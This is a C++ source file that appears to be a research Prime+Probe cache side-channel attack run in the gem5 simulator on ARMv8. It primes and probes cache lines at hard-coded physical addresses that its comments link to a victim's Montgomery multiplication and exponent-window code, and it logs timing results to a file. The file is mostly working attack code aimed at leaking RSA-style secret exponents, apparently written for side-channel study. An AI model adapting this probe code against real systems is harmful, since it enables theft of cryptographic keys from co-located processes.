
#include <stdio.h>
#include <unistd.h>
#include "timing.h"
#include "pp.h"
#include "m5_tools.h"
#include <iostream>
#include <array>
#include <fstream>
#include <sstream> 
#include <signal.h>
#include <sys/types.h>
#include <sys/stat.h>




template<typename T,size_t set_size=1024,size_t offset=0>
struct QuietCacheAccess{
    char set_alloc[set_size];
    T& operator() (){
        return *reinterpret_cast<T*>(&set_alloc[offset]);
    }
};
volatile bool ready=false;
volatile bool finish=false;
void main_attack();
std::array<QuietCacheAccess<PpSynResult_t>,800000> array;//700000
PpVictim_t* vic1,*vic2;
PpVictim_t* vic3;
PpVictim_t* vic4;
PpVictim_t* vic5;
PpVictim_t* vic6;
PpCacheInfo_t ci;
PpTask_t* ta;
long long unsigned start,end;

static void user_signal1(int no){
    printf("signal received:USR1\n");
    ready=true;
}
static void user_signal2(int no){
    printf("signal received:USR2\n");
    finish=true;
}
int main(int argc, char* argv[]) {
    if(signal(SIGUSR1, user_signal1) == SIG_ERR){
        printf("signal error\n");
    }
    if(signal(SIGUSR2, user_signal2) == SIG_ERR){
        printf("signal error\n");
    }
   arm_v8_timing_init();
   // printf() displays the string inside quotation
   printf("hello i'm an attack @ %lx\n",ppVirt_to_Phys((void*)0x0000000000400000));
   ci=PpCacheInfo_ARMinit(PP_1MB,16);
   ta=PpTask_init(&ci);
   ta->aberrant_ct=300;
   //PpTask_t* ta=PpTask_init(&ci,0x60624C0,PP_VICTIM_PHYS);
   vic1=PpVictim_init(0x60c3cc0,PP_VICTIM_PHYS);//start of mont mul
   vic2=PpVictim_init(0x6063080,PP_VICTIM_PHYS);//0x6063080->before the continue when skipping zero (start of window)
   vic3=PpVictim_init(0x60c3d00,PP_VICTIM_PHYS);//after the window computing (during the Wbits dependant multiplication) (end of window)
   //montmut 0x6061ba4(0x6061b80) -> 0x6061c50 (0x6061c40) -> 0x6061c24 (0x6061c00) 
   //vic4=PpVictim_init(0x6062400,PP_VICTIM_PHYS);
   
   //vic5=PpVictim_init(0x6062480,PP_VICTIM_PHYS);
   //0x60623C0-> start of while loop
   //0x6066240 -> memset loop (memset is only called by Mont_mul when in loop)
   //60624c0 wbits building (inside window)
   // 0x6061b00 start of montmul: 6061b80:for loop

   //vic6=PpVictim_init(0x6062540,PP_VICTIM_PHYS);// 0x6062280 -> mpi exp precompute loop 1<<wsize times
   PpTask_dbg(ta);
   PpTask_prime_victim(ta,vic1,PP_TRUE);
   PpTask_prime_victim(ta,vic2,PP_TRUE);
   PpTask_prime_victim(ta,vic3,PP_TRUE);
   //PpTask_prime_addr(ta,vic4,PP _TRUE);
   //PpTask_prime_addr(ta,vic5,PP_TRUE);
   //PpTask_prime_addr(ta,vic6,PP_TRUE);
   //m5_roi();
    register size_t i;
    i=0;
    while(!ready){
        auto& a=array[i];
        auto& ap=a();
        ap.victim_addr=0xdeadbeef;
        i+=2000;
        if(i>=array.size())i=0;
    };

    main_attack();
   return 0;
}
char buffer[255];

void main_attack() {
    size_t last_i=0;
    std::cout<<"start tick:"<<m5_rpns()<<std::endl;
    arm_v8_timing_init();
   while(1){
       register size_t i asm("x27");
       i=0;
       while(i<array.size()){
           auto& a=array[i];
            switch (i%3)
            {
            case 0:
                PpTask_probe_victim(ta,vic1);
                PpTask_victim_result_quiet_dbg(ta,vic1,&a());
                //PpVictim_invert_dir(vic1);
                break;
            case 1:
                PpTask_probe_victim(ta,vic2);
                PpTask_victim_result_quiet_dbg(ta,vic2,&a());
                //PpVictim_invert_dir(vic2);
                break;
            case 2:
                PpTask_probe_victim(ta,vic3);
                PpTask_victim_result_quiet_dbg(ta,vic3,&a());
                //PpVictim_invert_dir(vic3);
                break;
            case 3:
                PpTask_probe_victim(ta,vic4);
                PpTask_victim_result_quiet_dbg(ta,vic4,&a());
                PpVictim_invert_dir(vic4);
                break;
            case 4:
                PpTask_probe_victim(ta,vic5);
                PpTask_victim_result_quiet_dbg(ta,vic5,&a());
                PpVictim_invert_dir(vic5);
                break;
            case 5:
            default:
                PpTask_probe_victim(ta,vic6);
                PpTask_victim_result_quiet_dbg(ta,vic6,&a());
                break;
            }
        last_i=++i;
        if(finish) break;
       }
       
       //f_out.open("output",std::ios::out);
       //f_out<<"output batch:"<<std::endl;
       std::cout<<"outputing batch"<<std::endl;
       int j=0;
       size_t curr_offset=0;
       for(size_t j=0;j<last_i;j++){
           auto a=array[j];
           if(j%1000==0){
               std::cout<<"batch:"<<j<<std::endl;
           }
           //std::stringstream ss;
           //ss<<"["<<j<<"]"<<std::hex<<a().victim_addr<<std::dec<<":["<<a().start<<","<<a().end<<"]>m="<<a().max<<",av="<<a().average<<",sec="<<a().sec_max<<";"<<std::endl;
           size_t len=snprintf(buffer,255,"[%i]%lx:[%li,%li]>m=%li,av=%li,sec=%li;\n",j,
           a().victim_addr,
           a().start,a().end,
           a().max,a().average,a().sec_max
           );
           //size_t len=ss.str().length();
           m5_write_file(buffer,len,curr_offset,"output.log");
           curr_offset+=len;
       }
       //f_out<<"batch end:"<<std::endl;
       std::cout<<"batch finish"<<std::endl;
       //f_out.close();
       m5_exit(0);
        PpTask_prime_victim(ta,vic1,PP_FALSE);
        PpTask_prime_victim(ta,vic2,PP_FALSE);
        PpTask_prime_victim(ta,vic3,PP_FALSE);
   }
   //m5_roi();
   while(1){
       start= arm_v8_get_timing();
        sleep(1);
       end= arm_v8_get_timing();
       printf("Attack : hi i'm still running %llu\n",end-start);
       
   }
   arm_v8_timing_terminate();
}
